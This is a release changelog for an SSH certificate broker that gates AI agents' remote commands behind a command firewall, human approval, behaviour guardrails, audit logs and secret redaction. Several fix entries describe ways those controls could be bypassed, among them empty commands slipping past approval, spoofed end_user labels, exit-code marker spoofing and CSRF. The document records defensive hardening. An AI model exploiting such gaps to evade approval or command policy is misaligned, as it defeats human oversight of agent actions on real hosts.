  binary is refused; if `state_db` is set and cannot be opened or migrated,
  the service refuses to start (fail-closed). `statedb_errors_total` counts
  best-effort write failures (in-memory state diverged from disk until the
  next restart) — alert on any increase.
- **Signer grants/waivers persist** (`state_db` in `signer.json`).
  Write-through with the in-memory map still the only state consulted on the
  decision path (zero I/O on `/v1/sign`): `Add` is insert-first (a grant that
  cannot be persisted fails the API call), expiry/supersede sweeps are
  best-effort (an expired row is filtered out on load), and **revocation is
  deliberately hard** — the row is deleted before the in-memory grant, so a
  revoked grant can never resurrect on restart after the operator saw a
  success. Live rows are reloaded at startup with their waiver patterns
  recompiled; approve-and-learn waivers keep their caller/end-user/elevation
  binding across restarts.
- **Approval registry persists** (`state_db` in `control-plane.json`),
  including the original wire request (public material only — the broker's
  ephemeral *public* key), so a pending or approved-but-uncollected request
  survives a restart and the polling broker still collects its certificate.
  `Create` is insert-first; `Decide` and consume transitions are written
  through; terminal entries inside the purge window are restored too, so a
  poller sees `denied`/`approved` instead of a 404. The `issuing` flag is an
  intra-process concurrency gate and is intentionally not persisted: after a
  restart an approved-but-unconsumed request is consumable again — exactly
  once. Behaviour baselines stay in-memory by design (they re-learn).
- New e2e lab `lab/run_state_lab.sh` (no sshd needed): grant survives a
  signer restart and its revocation is durable; a pending approval survives a
  control-plane restart, is approved afterwards, the poller gets the
  certificate, and the consumed approval stays consumed across another
  restart.

### Documentation
- THREAT_MODEL gap #5 updated: restart-survival vs multi-instance, and the
  consume crash window (a crash between certificate issuance and the
  `consumed` write re-exposes the approval once, bounded by the approval and
  certificate TTLs). OPERATIONS "what survives a restart"; deploy checklist
  and example configs gain `state_db` (with the WAL `-wal`/`-shm` backup
  note).

### Internal
- `GrantStore.Revoke` now returns `(bool, error)`; the grant-revoke API
  answers 500 and keeps the grant when the durable delete fails.
- New dependency `modernc.org/sqlite`, confined to `internal/statedb` — the
  driver links only into `signer` and `control-plane`, not the broker
  frontends.

## [v1.32.0] - 2026-07-02

Secret redaction (threat-model gap #8): an opt-in `redact` config block on the
three services masks secrets embedded in commands at every persistent or
outbound sink, replacing them with `[REDACTED:<rule>]`.

### Added
- New `internal/redact` package: named RE2 rules, built-in defaults
  (password/token flags, the attached `mysql -p<pass>` form, `VAR=secret`
  assignments with `_`-delimited keyword matching, URI `user:pass@`,
  `Authorization` headers, JWTs, AWS/GitHub/GitLab/Slack tokens, private-key
  blocks) plus operator-defined `patterns` (a `(?P<secret>...)` group masks
  only the secret and keeps the rest of the match as forensic context;
  `disable_defaults` keeps only the operator rules). An invalid pattern is a
  startup error (fail-closed), and overlapping rules never re-mask another
  rule's marker.
- Redaction choke-points, so no call site can be missed:
  - `audit.Log`: the free-text fields (`command`, `err`, `warning`, `anomaly`)
    are masked **before the entry is signed** — the Ed25519 signature and hash
    chain cover the redacted content, `broker-ctl audit verify` is unaffected,
    and the original text is never persisted (irrecoverable by design).
  - `recording.Recorder`: every ASCIIcast event is masked. Input events carry
    one full command line per event (reliable); output arrives in arbitrary
    chunks, so a split secret can escape a pattern (documented best-effort).
  - Control-plane notifier: the approval notification payload
    (log/webhook/Teams) is masked. The approval registry keeps the original
    command — the mTLS approval UI (`/ui/approvals`) and `GET /v1/approvals`
    show the approver exactly what will run, and the approved request
    forwarded to the signer is untouched.
- `redact` config key in the broker (`config.json`), signer (`signer.json`)
  and control plane (`control-plane.json`). Present — even empty `{}` —
  enables the built-in defaults; absent = disabled (backward compatible).
  Redaction never touches the decision path: the signer and the certificate
  force-command always see the original command.

### Documentation
- New "Redaction is best-effort" section in SECURITY.md (limits: regex ≠ DLP,
  chunked output, decision path untouched by design, false-positive escape
  hatch); THREAT_MODEL gap #8 updated from "no redaction" to "opt-in,
  best-effort"; `redact` blocks in the three example configs; config reference
  regenerated.

## [v1.31.1] - 2026-07-02

### Fixed
- Deployment: the signer config moves to the service-owned state directory
  `/var/lib/ssh-broker/signer/signer.json`. v1.31.0's `ReadWritePaths` fix (#38)
  removed the systemd barrier to the durable policy-mutation API
  (`broker-ctl policy add/remove`), but the POSIX permission barrier remained —
  `/etc/ssh-broker` is `root:ssh-broker 0750`, so the `ssh-broker` service user
  could not create `signer.json.tmp` for the temp-file+rename and every durable
  mutation still failed `EACCES`. Placing the signer config where the service
  owns it (and reverting the now-unnecessary `ReadWritePaths`, keeping `/etc`
  read-only for the service) lets durable mutations persist while the PKI and
  the other services' configs stay root-owned in `/etc`. Binaries are unchanged
  from v1.31.0; this is a deploy-artifact + docs fix. The installer seeds the
  signer config to the new location; the systemd unit points `-config` there.

## [v1.31.0] - 2026-07-02

Security & correctness audit pass. Fourteen findings across the signer, control
plane, broker-ctl, deployment artifacts and docs.

### Security
- Signer rejects an empty one-shot command. An empty command baked **no**
  force-command into the certificate (an unrestricted host credential) and, on
  a denylist or approval-only host, slipped past the command firewall and the
  human-approval gate. Rejected at the authoritative layer (#37).
- The control plane no longer trusts an unauthenticated, broker-supplied
  `end_user` for the approver's display, the notifier, or the forward to the
  signer unless the broker CN is a trusted forwarder — a malicious broker could
  otherwise label a command as coming from a trusted admin to bias the human
  decision (#40).
- `broker-ctl` no longer searches the current working directory for
  `broker-ctl.json`, and a relative default cert/key/ca resolves against the
  loaded config file's directory rather than the CWD, so a planted file cannot
  redirect the CLI's mTLS endpoint or CA trust anchor (#39, #42).
- The approval webhook/Teams notifier requires an `https` URL (`http` only for a
  loopback relay), preventing cleartext leakage of approval details; the legacy
  Teams MessageCard no longer enables markdown, which could inject links into
  the approver's notification (#44, #43).

### Fixed
- The signer systemd unit adds `ReadWritePaths=/etc/ssh-broker` so the durable
  policy-mutation API can persist to `signer.json`; under `ProtectSystem=strict`
  it was failing `EROFS` while in-memory grants and SIGHUP reload masked it (#38).
- The release workflow builds via `make dist`, so the published artifact ships
  the `control-plane` binary (the shipped unit had nothing to exec), `deploy/`
  and the example configs, with the version injected (#41).
- A per-host `max_ttl_seconds` above the 900s certificate cap is rejected at
  config load instead of failing every issuance at request time (#45).
- The signer rate-limiter bucket map stays strictly bounded — least-recently-used
  eviction when pruning frees nothing (#46).

### Documentation
- `ssh_list_servers` return table documents `allow_file_transfer`; the README
  stdio bullet lists the file-transfer tools; the OPERATIONS reference-config
  table includes `broker-ctl.example.json`; `config.example.json` gains a
  `file_transfer_max_bytes` example (#47–#50).

## [v1.30.0] - 2026-07-02

### Added
- `GET /v1/policy/hosts` on the signer: full host-policy read (the current
  in-memory table, same schema as the signer.json `hosts` object, including
  the fields `GET /v1/hosts` withholds from brokers — principal, TTLs,
  `allowed_callers`, `command_policy`). Auth is the `reload_callers` tier,
  like the policy mutation APIs; every read attempt is audited
  (`policy-read` / `policy-read-denied`).
- `broker-ctl host list --remote`: renders the live policy from a running
  signer over mTLS with the same columns as the local view — the recommended
  post-deploy end-to-end check. A non-200 is a hard failure (no silent
  fallback to the reduced `/v1/hosts` view).
- broker-ctl client parameters file: the remote commands (`reload`,
  `policy add/remove/grant/grants/revoke`, `approval list/allow/deny`,
  `host list --remote`) resolve `--url/--cert/--key/--ca` with per-parameter
  precedence **flag > env > file > default**. File search order:
  `--client-config`, `$BROKER_CTL_CONFIG`, `./broker-ctl.json`,
  `~/.config/broker-ctl/config.json`, `/etc/ssh-broker/broker-ctl.json`
  (seeded by `deploy/install.sh`). Env vars:
  `BROKER_CTL_SIGNER_{URL,CERT,KEY,CA}`, `BROKER_CTL_CP_{URL,CERT,KEY,CA}`.
  New `broker-ctl.example.json`, validated against the struct in CI.
- The signer-facing remote commands accept `--url`, so none of them need a
  local `signer.json` anymore (its `listen` field remains the last-resort
  URL fallback).

## [v1.29.0] - 2026-07-02

### Added
- Production deployment artifacts under `deploy/`: hardened systemd units for
  the three daemons (`ssh-broker-signer`, `ssh-broker-control-plane`,
  `ssh-broker-mcp-http`) with full sandboxing (`ProtectSystem=strict`, empty
  capability bounding set, syscall filtering), `StateDirectory`-managed audit
  log directories under `/var/lib/ssh-broker/<svc>/`, `systemctl reload`
  (SIGHUP) wired to the signer's hot-reload, and an optional
  `EnvironmentFile=/etc/ssh-broker/<svc>.env` for `AZURE_*` credentials when
  CA custody is Azure Key Vault.
- `deploy/install.sh`: idempotent root installer — creates the `ssh-broker`
  system user, the `/etc/ssh-broker` + `/etc/ssh-broker/pki` layout, installs
  binaries and units, and seeds configs from the examples without ever
  overwriting an existing real config (safe for upgrades).
- `make dist`: release tarball (`dist/ssh-broker-<version>.tar.gz`) bundling
  the binaries, `deploy/`, and the example configs the installer seeds from.
- `deploy/README.md`: production checklist presenting **CA custody as an
  explicit operator choice** — `akv` (Azure Key Vault; the private key never
  leaves the vault; RSA/EC only) vs `pem` (local file; lab/dev) — plus
  default-deny `callers`, rate limiting, monitor binding, and upgrade caveats
  (in-memory approvals/sessions).
- Vendor-agnostic agent skill `.agents/skills/deploy/SKILL.md` (symlinked from
  `.claude/skills`): the judgment layer over the deterministic tooling —
  preflight policy checks, the custody question, reload-vs-restart decision,
  and post-deploy health verification.
- New § 8 "Production deployment" in OPERATIONS.md.

## [v1.28.0] - 2026-07-02

### Added
- Built-in approval UI on the control plane's mTLS listener:
  `GET /ui/approvals` (pending-first list, auto-refresh) and
  `GET /ui/approvals/{id}` (request context with Approve / Deny and an
  optional approve-and-learn TTL). Server-rendered `html/template`, no new
  dependency, no external assets. Decisions are same-origin JavaScript POSTs
  to the existing `/v1/approvals/{id}` API, so the audit trail, broker/approver
  role separation, and the four-eyes self-approval guard apply unchanged. Auth
  is the browser's mTLS client certificate (CN in `approval.callers`).
  `approval_url_template` can now point notification links at
  `https://<control-plane>/ui/approvals/{id}`.

### Security
- `POST /v1/approvals/{id}` requires `Content-Type: application/json` (415
  otherwise): CSRF hardening for the browser UI — mTLS client certificates are
  ambient credentials and an HTML form with `enctype=text/plain` can smuggle a
  JSON-shaped body cross-site; the media-type requirement stops forms, and a
  cross-origin `fetch` carrying it is stopped by the CORS preflight (the server
  sends no CORS headers). `broker-ctl` already sent the header.

## [v1.27.0] - 2026-07-02

### Added
- Two new MCP tools, `ssh_put_file` and `ssh_get_file`, built on the one-shot
  certificate machinery (no SFTP subsystem, no new dependency): the transfer is
  a force-command one-shot (`cat > path` / bounded `head -c` read) with content
  streamed over stdin/stdout; binary data via base64. A file larger than the
  cap is an error, not a truncation. The content's sha256, size, and path are
  recorded in dedicated `file_put`/`file_get` audit entries correlated with the
  `executed` entry by serial.
- New per-host gate `allow_file_transfer` (default **false**, secure by
  default) in the signer HostPolicy and broker local-mode HostConfig, enforced
  at signing time via the new `file_transfer` intent/wire flag, exposed in
  `GET /v1/hosts` and `ssh_list_servers`, and manageable with
  `broker-ctl host add --file-transfer`. The generated transfer command remains
  subject to the host's `command_policy`.
- Broker config `file_transfer_max_bytes` caps transfer size (default 512 KiB;
  the HTTP MCP frontend's 1 MiB body bound must fit base64-encoded content).

## [v1.26.0] - 2026-07-02

### Added
- Every service accepts an optional `monitor_listen` config key that starts a
  separate plain-HTTP listener with `/healthz` (liveness) and `/metrics`
  (Prometheus text exposition format, no new dependencies). The broker key
  covers all three broker frontends.
- Initial metric inventory, fed from the existing audit funnels:
  `signer_sign_requests_total{outcome}` (including the un-audited
  `rate-limited` outcome), `controlplane_events_total{outcome}`,
  `controlplane_approvals_pending`, `broker_events_total{outcome}`,
  `broker_sessions_active`, and `audit_append_failures_total` — the
  machine-readable signal for threat-model gap #9 (audit is fail-open); alert
  on any increase.

## [v1.25.0] - 2026-07-02

### Security
- The signer enforces an optional per-CN rate limit on `POST /v1/sign`
  (`sign_rate_limit_per_min`, hot-reloadable), closing threat-model gap #4 on
  opt-in: a token bucket keyed on the authenticated mTLS peer CN — not
  `on_behalf_of` — checked before body parsing. Excess requests get `429` with
  a `Retry-After` hint; rejections are deliberately not audited so the
  tamper-evident log cannot become the flooding amplifier. 0/absent = disabled
  (backward compatible).

## [v1.24.0] - 2026-07-02

### Security
- The `callers` RBAC table supports a reserved `"_default"` entry that unlisted
  broker CNs inherit, closing threat-model gap #6 on opt-in:
  `"_default": {"allowed_groups": []}` makes the table default-deny, so
  forgetting to list a new CN fails closed instead of open. Explicit entries
  always win over `_default`.

### Added
- `broker-ctl callers add` accepts an explicitly-empty `--groups ""` to write a
  deny-all `allowed_groups: []` entry (required to create the `_default`
  default-deny entry from the CLI; an omitted `--groups` is still a usage error).

### Documentation
- Audited the whole doc set against the code and fixed the drift (#18): the
  generated config reference now covers the broker/MCP config (docgen recurses
  into nested structs and resolves const-named routes), API status codes match
  the handlers, and stale binary/package inventories were completed.
- Refreshed handoff, architecture, and changelog notes for post-v1.23.5 audit
  hardening and the scoped approve-and-learn waiver behavior.
- Corrected runtime-grant list examples so allow-grants and approval-waivers show
  their distinct fields and match the `broker-ctl policy grants` output.

### Fixed
- Approve-and-learn approval waivers are now scoped to the effective broker caller
  and OIDC end user that were approved, instead of clearing re-approval for every
  subject that can reach the same host/command.
- Persistent shell/PTY session readers now cap a single unterminated stdout line
  before buffering it, so a remote command cannot bypass `maxOutputBytes` by
  emitting a huge line without a newline.
- `broker-ctl reload` now matches the local process basename exactly before
  sending SIGHUP, avoiding accidental signals to unrelated commands whose name
  merely contains `signer`.

## [v1.23.5] - 2026-06-30

### Documentation
- Corrected post-release documentation drift for v1.23.4 and clarified that
  session preflight revalidates authorization, elevation, PTY, and command policy.
- Corrected the context-propagation notes: `SessionExec` now uses caller context,
  while AKV signing is bounded by the signer's own timeout because `crypto.Signer`
  has no context parameter.
- Removed fixed test-count numbers from the handoff document and kept only the
  stable coverage areas.

### Fixed
- Behavior guardrails in `enforce` mode no longer learn a novel host/command
  before approval is granted. Repeating the same unapproved anomaly keeps
  returning `202` instead of silently entering the subject baseline.
- `ssh_session_exec` now revalidates every bastion hop as `role=bastion` before
  the target command preflight, so signer reloads that revoke jump-host access
  also stop already-open sessions on their next command.
- New `ssh_execute` and `ssh_session_open` calls refresh `/v1/hosts` immediately
  before building SSH hops and fail closed on refresh errors, avoiding stale
  `addr`/`host_key`/`jump` data for new connections.
- The control-plane config loader now rejects unknown `behavior.mode`,
  `approval.notifier`, and `approval.teams_format` values at startup instead of
  silently disabling guardrails or falling back to the log notifier.
- Made broker shutdown idempotent, including repeated `Engine.Close()` calls.
- Canonicalized approve-and-learn waiver elevation so `sudo_user=""` and
  `sudo_user="root"` match the same effective sudo target.
- Propagated `preflight` from the signer HTTP request into the internal signing
  intent.
- Hardened persistent shell session markers against `printf()` function
  redefinition, so `shell`/`pty` sessions cannot spoof the reported exit code by
  shadowing the marker emitter.
- Rejected `ssh_session_exec` on an already-open session when the current signer
  host route (`addr`/`user`/`host_key`/`jump`) no longer matches the route used
  to open that session.

## [v1.23.4] - 2026-06-30

### Fixed
- **Session preflight now carries PTY state.** `ssh_session_exec` preflight sends
  the live session's PTY bit to the signer, so a policy reload that disables
  `allow_pty` also stops already-open `mode=pty` sessions on their next command.

### Documentation
- `control-plane.example.json`, API, operations, architecture, and handoff docs
  now describe the approved-but-uncollected approval TTL and the current v1.23.x
  session-preflight behavior.

## [v1.23.3] - 2026-06-30

### Fixed
- **Approved requests now expire if they are not collected.** Once a human
  approves an operation, the broker must redeem it within the approval TTL; stale
  approved-but-unconsumed requests can no longer issue a certificate later.
- **Session command preflight now follows current signer policy.** Every
  `ssh_session_exec` is rechecked with `dry_run=true` + `preflight=true`, so
  signer reloads affect already-open sessions. `mode=exec` commands enforce the
  new policy on the next call, and existing `shell`/`pty` sessions are blocked
  once a command policy becomes active.

### Documentation
- Clarified that session command filtering is broker-preflighted but not
  host-enforced, fixed the persistent-session serial examples, and updated the
  session/preflight API wording.

## [v1.23.2] - 2026-06-30

### Fixed
- **Approved requests survive transient signer failures.** The control plane now
  burns an approval only after the signer returns a certificate or preflight
  decision, while still preventing concurrent double issuance.
- **Broker HTTP responses preserve audit-mode warnings.** `/v1/ssh_run` now
  includes optional `warnings` so clients can see command-policy audit findings.

### Documentation
- API/MCP return-field documentation now lists `warnings`, and the security scope
  no longer describes session command firewalling as entirely absent.

## [v1.23.1] - 2026-06-30

### Fixed
- **Session exec preflight is now scoped to command-policy hosts.** `mode=exec`
  sessions on unrestricted hosts no longer call the signer before every
  `ssh_session_exec`; hosts with `command_policy` still preflight each command.
- **Executable preflights now pass through control-plane behavior guardrails.**
  Pure dry-runs still bypass guardrails, but `dry_run=true` + `preflight=true`
  is treated as an imminent execution and can be rate-limited or escalated.

### Documentation
- Main example configs now use `enforcement: "enforce"` by default and document
  `audit` as a baseline-collection mode.
- API and architecture documentation updated for executable preflight.

## [v1.23.0] - 2026-06-30

### Added
- **Command-policy audit mode.** `command_policy.enforcement` now accepts
  `"audit"` (default remains `"enforce"`). Audit mode lets commands run while
  returning and auditing warnings such as `would_deny` and
  `would_require_approval`, so operators can collect a baseline before enforcing
  allow/deny/approval rules. In composed policies, any enforcing policy wins; a
  host is audit-only only when every restricting policy is audit.
- **Command firewall for `ssh_session_exec` in `mode=exec`.** Hosts with
  `command_policy` now allow `ssh_session_open mode=exec`; the broker preflights
  each `ssh_session_exec` with the signer before opening the SSH exec channel.
  Denied or approval-gated commands are blocked in enforce mode and returned as
  warnings in audit mode. `shell` and `pty` sessions remain rejected on
  command-policy hosts.

### Changed
- `broker-ctl host add` supports `--policy-enforcement enforce|audit` and
  preserves that field during partial `--force` command-policy updates.
- MCP execution outputs now include optional `warnings`, and audit entries can
  carry a `warning` field for audit-mode policy observations.

## [v1.22.1] - 2026-06-30

Patch release correcting the incomplete client-cancellation fix from v1.22.0 (it
only covered PTY executions) and a strict-config-validation blind spot for
`_`-prefixed map entries.

### Fixed
- **Client cancellation now aborts non-PTY SSH executions too.** The v1.22.0
  cancellation fix only reached the PTY branch of `ExecOnce`; the common non-PTY
  path (`ssh_execute` and exec-mode sessions) still ran to the 10-minute timeout
  after a client disconnect. Both branches now share a single `waitResult` core
  (unit-tested), so the cancellation and timeout handling cannot diverge again.
- **Cancelling a shell/PTY session command now tears down the SSH channel**, so the
  remote command actually stops instead of lingering until the session is closed or
  reaped.
- **Strict config validation no longer has a blind spot for `_`-prefixed map
  entries.** The strict pass stripped every `_`-prefixed key, so a typo nested inside
  an entry whose identifier starts with `_` (e.g. a host `"_x"` with a misspelled
  field) went undetected — and on default-open fields could widen access. Stripping
  now distinguishes comments (the `_*_comment` / `_*_example` convention, or a
  `_`-prefixed key with a scalar value such as an inline `_note`) from real data (a
  `_`-prefixed object/array entry, or `_default`), so data entries reach validation
  while inline comments are still ignored.

### Documentation
- THREAT_MODEL.md no longer lists the certificate TTL as a session mitigation: for an
  established session the bound is `session_idle_seconds` / `session_max_seconds`, not
  the cert TTL.

## [v1.22.0] - 2026-06-30

Config and session hardening: fixes a v1.21.0 regression that could drop real
`_`-prefixed config keys, two session-management defects (unauthorized close
refreshing the idle timer; client cancellation not aborting commands), and corrects
the session-lifetime documentation.

### Fixed
- **Strict config no longer drops real `_`-prefixed map keys.** `confcheck.Strict`
  (the runtime loader path added in v1.21.0) stripped every `_`-prefixed key before
  decoding, which would silently delete a legitimate map entry whose key begins with
  `_` — e.g. a broker CN `_ci` in `callers`, whose removal makes that CN fall back to
  default-open. The loader now loads the real value with a lenient pass and uses the
  strip+strict pass only to detect unknown struct fields (typos), so `_`-prefixed map
  data is preserved while a misspelled control is still rejected.
- **Unauthorized `CloseSession` no longer refreshes a session's idle timer.** It went
  through `get()`, which updated `lastUsed` before the ownership check, so a caller
  holding a leaked `session_id` could keep another caller's session alive against the
  idle reaper. Ownership is now checked and the session removed atomically, without
  touching `lastUsed` (C1).
- **Client cancellation now aborts in-flight SSH commands.** `SessionExec` ignored its
  context and `ExecOnce` had none, so a disconnected MCP/HTTP client left the remote
  command running until the 10-minute execution timeout. The request context is now
  threaded through `ExecOnce` and the shell/PTY `Exec`; on cancellation the command is
  signalled and the channel closed.

### Documentation
- Corrected the session-lifetime docs (USAGE.md and the `ssh_session_open` /
  `ssh_session_close` MCP descriptions): an established session is closed by
  `session_idle_seconds` / `session_max_seconds`, **not** by the certificate TTL
  (OpenSSH validates the certificate only at authentication). Set `session_max_seconds`
  to the maximum exposure window you accept.

## [v1.21.0] - 2026-06-30

Config-safety hardening: the runtime loaders now reject unknown/misspelled keys so a
typo cannot silently leave a security control open. No change to the wire protocol or
the broker's runtime behaviour.

### Security
- **Config is strictly decoded at load (fail-closed on unknown keys).** The runtime
  loaders (signer, control plane, broker — startup, reload, and the policy-mutation
  path) now reject a config with an unrecognised or misspelled key instead of silently
  ignoring it, so a typo in a security control (`sign_callers`, `allowed_callers`,
  `callers`, …) can no longer quietly leave a default-open setting. Comment keys (`_*`)
  and the reserved `_default` group are still accepted (`internal/confcheck.Strict`).

### Documentation
- OPERATIONS.md documents `sign_callers` / the broker–approver role separation and the
  strict config validation.

### Internal
- Documented why `crypto/rand.Read` errors are intentionally discarded in the id/marker
  helpers (on Go 1.24+ it never returns an error — it crashes on RNG failure — so the
  discarded return is not a fail-open path).

## [v1.20.0] - 2026-06-30

Security hardening of the control plane and the mTLS caller identity — no change to
the broker's runtime behaviour or the wire protocol.

### Security
- **Control-plane broker/approver role separation.** The signing path (`/v1/sign`,
  `/v1/hosts`, `/v1/sign/result`) is now restricted to brokers: a new `sign_callers`
  allowlist pins which CNs may sign, and with no list a CN in `approval.callers` is
  denied the sign path (an approver is not a broker — secure by default). This closes a
  role-confusion gap where an approver certificate, signed by the same `client_ca`,
  could originate signing requests.
- **mTLS rejects an empty or malformed CN.** `auth.CallerCN` now fails closed on an
  empty common name or one containing control characters, instead of treating it as an
  unlisted (default-open) identity.

### Fixed
- **Control plane forwards host `groups` on `GET /v1/hosts`.** The group labels were
  dropped when re-serialising the host list, so an OIDC user with groups saw zero hosts
  in `ssh_list_servers` behind the control plane. Restores the documented `/v1/hosts`
  contract.

## [v1.19.0] - 2026-06-30

Relicensing and documentation infrastructure: the project is now **GPL-3.0**, and the
docs are published to **GitHub Pages** with a CI pipeline that keeps them from drifting
from the code. No change to the broker's runtime behaviour, API, config, or tools.

### Changed
- **Relicensed from proprietary to GPL-3.0.** `LICENSE` is now the GNU General Public
  License v3.0; README updated accordingly.
- **Wiki mirror enabled.** The one-way docs→Wiki CI job is on (`ENABLE_WIKI_MIRROR`);
  it pushes with `GITHUB_TOKEN` (falls back to a `WIKI_TOKEN` PAT if one is set).
- **Documentation moved to `docs/` and published to GitHub Pages**, built from the
  repo's Markdown by `mkdocs-material` (single source of truth, reviewed in the same
  PR as the code). A one-way CI job optionally mirrors the docs to the read-only
  GitHub Wiki.

### Added
- **Anti-drift documentation pipeline.** `tools/docgen` regenerates
  `docs/reference/{endpoints,mcp-tools,config,cli}.md` from the actual HTTP routes,
  MCP tool schemas (enumerated from the live server), config structs, and the
  `broker-ctl` CLI; CI fails if the committed reference differs. The example configs
  are validated against their Go structs (`internal/confcheck`), and `mkdocs build
  --strict` fails on a broken link or anchor. New `make docs-gen|docs-check|docs-serve`.

## [v1.18.0] - 2026-06-19

Dynamic command policy: a runtime overlay composed on top of the file baseline so the
firewall can be loosened temporarily without editing `signer.json` — widen an allowlist
for a TTL (grants), or skip re-approval for a vouched-for command (approve-and-learn).
Both are widen-only and self-expiring; the file stays the source of truth.

### Added
- **Approve-and-learn — TTL'd approval waivers.** When a reviewer approves a
  `require_approval` command with `--learn`, the same command runs **without
  re-approval** for a TTL. Because `require_approval` is orthogonal to allow/deny, this
  is a new **`waive_approval`** grant dimension (suppress the approval gate for an
  already-allowed command), applied in `resolveCommandPolicy` after the allow check —
  so it only un-gates an allowed command, never widens allow/deny (no inversion risk;
  works on any host, incl. default-allow ones carrying a `require_approval` rule). The
  waiver is minted **signer-internally**: the control plane carries the learn intent on
  the approved sign and the signer mints a waiver scoped to the approved broker caller
  and OIDC end user, honoured only from a `trusted_forwarder` (like `approved`) — no new
  auth tier, a broker can neither self-approve nor self-learn. A waiver is bound to the
  exact command, **elevation** (`sudo`/`sudo_user`), caller, and end user that were
  approved — approving a non-sudo command never waives its root variant, and another
  subject still needs its own approval. Waivers appear in `policy grants` and are revoked
  like any grant; the TTL
  is clamped to `max_grant_ttl_seconds`; re-learning refreshes the single waiver (no
  duplicate accumulation) and expired ones are purged periodically; every mint is audited
  (`approval-waiver-created`) and linked to its approval id.

  ```bash
  broker-ctl approval allow <id> --learn --ttl 2h   # approve once, skip re-approval for 2h
  broker-ctl policy grants                          # shows waive-approval[^cmd$]
  broker-ctl policy revoke <grant-id>               # end it early
  ```

- **Runtime command-policy grants (dynamic widening overlay).** A grant temporarily
  **widens** an allowlist host without editing `signer.json` — a set of `allow`
  patterns that **expire on their own** after a TTL. Grants are the in-memory dynamic
  overlay on top of the durable file baseline, composed at decision time
  (`internal/signer/grants.go` `GrantStore` / `GrantProvider`, injected in
  `resolveCommandPolicy`). They **survive config reloads** and are dropped on a signer
  restart (TTL'd; fail-safe). New signer API (auth `reload_callers`, audited):
  - `POST /v1/policy/hosts/{host}/grants` — create `{ "allow":[...], "ttl_seconds":N, "caller":"", "end_user":"" }` → `201 { id, host, expires_at }`.
  - `GET /v1/policy/grants` — list active grants.
  - `DELETE /v1/policy/grants/{id}` — revoke.
  - `broker-ctl policy grant|grants|revoke` clients; optional `max_grant_ttl_seconds`
    config cap.

  ```bash
  broker-ctl policy grant  --host web01 --allow '^systemctl restart nginx$' --ttl 2h
  broker-ctl policy grants
  broker-ctl policy revoke <id>
  ```

  **Widen-only, enforced.** A grant carries only `allow` (never `deny` /
  `require_approval`) and is applied **only on a host that is already allowlist-active**
  — on a default-allow/denylist host it is refused (`409`), since injecting an allowlist
  there would invert the host to default-deny. `deny` still wins; creation is
  operator-only; the broker/agent can never create one.

## [v1.17.0] - 2026-06-19

Dynamic command-policy operations (Phase 0): manage the firewall without abandoning
the file as the source of truth — recommend changes from the audit, apply them with
a validated mutation API, and pick up edits automatically.

### Added
- **Validated policy mutation API on the signer.** `POST` / `DELETE
  /v1/policy/hosts/{host}/allow` add/remove a single command-policy allow regex
  for a host over mTLS, authorised by the existing `reload_callers` allowlist.
  Unlike a hand edit, the change is **validated by building the new state**
  (`CompileHostPolicies` + CA load) *before* it is persisted or applied: a bad
  regex, an unknown host, or a config that would not compile is rejected and
  nothing changes. On success the file is written **atomically** (temp+rename,
  preserving permissions, top-level keys and other hosts verbatim) and the
  in-memory policy is **swapped**, so disk and the running policy stay consistent;
  every attempt (changed / denied / failed) is recorded in the signed audit log.
  New `broker-ctl policy add|remove --host <h> --allow <regex>` client. This is the
  apply-side of `policy recommend` and the foundation for runtime grants.
- **Signer auto-reload (opt-in).** New `auto_reload_seconds` in `signer.json`: when
  > 0, the signer polls the config file's mtime and hot-reloads on change via the
  same validated, atomic, previous-state-preserving path as SIGHUP / `POST
  /v1/reload` (a half-written file mid-save is rejected and re-applied on the next
  tick). Dependency-free (mtime poll, no fsnotify). 0/absent = disabled. Removes
  the manual `broker-ctl reload` after a hand edit or a GitOps write.
- **`broker-ctl policy recommend`** — mines an audit log and prints advisory
  command-policy suggestions: **promote** (commands run or human-approved despite
  the current policy denying them — candidates for the allowlist), **dead-rule**
  (allow/deny patterns that never matched in the window — least-privilege cleanup),
  and **friction** (commands repeatedly denied). Read-only and advisory: it never
  changes policy. Attribution is by re-evaluation against the current compiled
  policy (`signer.PolicySet.Decide`), so it does not depend on the audit recording
  which rule matched. New `internal/policyrec`; `--audit <log>`, `--host`,
  `--since`, `--min-count`, `--json`.

## [v1.16.0] - 2026-06-19

Performance and maintainability pass (read-only audit of the hot-path packages,
then targeted fixes). No behaviour change to issuance, policy decisions, or the
wire protocol.

### Security
- **BehaviorTracker memory is now bounded (resource-exhaustion fix).** The
  control-plane anomaly/rate tracker kept per-subject state in maps that were
  only ever added to. A trusted forwarder rotating `end_user` values (subject =
  `<brokerCN>:<endUser>`), or any subject touching many distinct hosts/commands,
  could grow them without limit. The subject table is now capped
  (`max_subjects`, default 4096) with least-recently-seen + idle-TTL eviction
  (`subject_ttl_minutes`, default 1440), and each subject's host/command history
  is capped (`max_distinct_per_subject`, default 1024); once full, novelty
  detection for that dimension degrades to "seen" instead of growing or emitting
  unbounded approval escalations. New optional `behavior` config fields, all with
  sane defaults (`internal/control/behavior.go`).

### Changed
- **`CommandPolicy.Decide`/`decideOne` removed (single evaluator).** The request
  path has always evaluated through `PolicySet`; the parallel single-policy
  evaluator was test-only and had drifted (Spanish error strings vs the English
  `PolicySet` ones). It is deleted and its tests now run against `PolicySet{cp}`,
  leaving one source of truth for the AI-action firewall rule logic. The
  `command_policy` source (`internal/signer/cmdpolicy.go`) is also fully
  normalised to English.

### Performance
- **Parsed host keys are cached** (content-addressed by the authorized_keys
  line) instead of re-parsed per hop per request (`internal/broker/engine.go`).
- **`shellQuoteSession` rewritten** from O(n²) string concatenation to a single
  `strings.Builder` pass (`internal/broker/session.go`).
- **POSIX-shell parser pooled** (`sync.Pool`) and the AST printer hoisted out of
  the per-`CallExpr` loop in `extractCommands`; `buildConstraints` builds the
  cert KeyID with one `strings.Builder` instead of a slice + `Sprintf` + `Join`
  (byte-identical output, guarded by a test) (`internal/signer`).

### Fixed
- **Host-refresh goroutine lifecycle.** The remote-mode host-refresh goroutine
  had no stop channel and was not terminated by `Engine.Close()` (a leak in
  tests and repeated construction). It now exits on `Close`
  (`internal/broker/engine.go`).

## [v1.15.0] - 2026-06-19

### Added
- **`--version` on every binary.** All six commands (`signer`, `broker`,
  `control-plane`, `mcp-broker`, `mcp-broker-http`, `broker-ctl`) now print their
  build version and exit. Short, script-friendly form by default
  (`broker-ctl --version` → `v1.15.0`); detailed form with `--version --verbose`
  (Go toolchain, target os/arch, VCS revision and commit time). `broker-ctl` also
  gains the twin subcommand `broker-ctl version [--verbose]`. The infrastructure
  already existed (`internal/version` injected from the git tag by the Makefile);
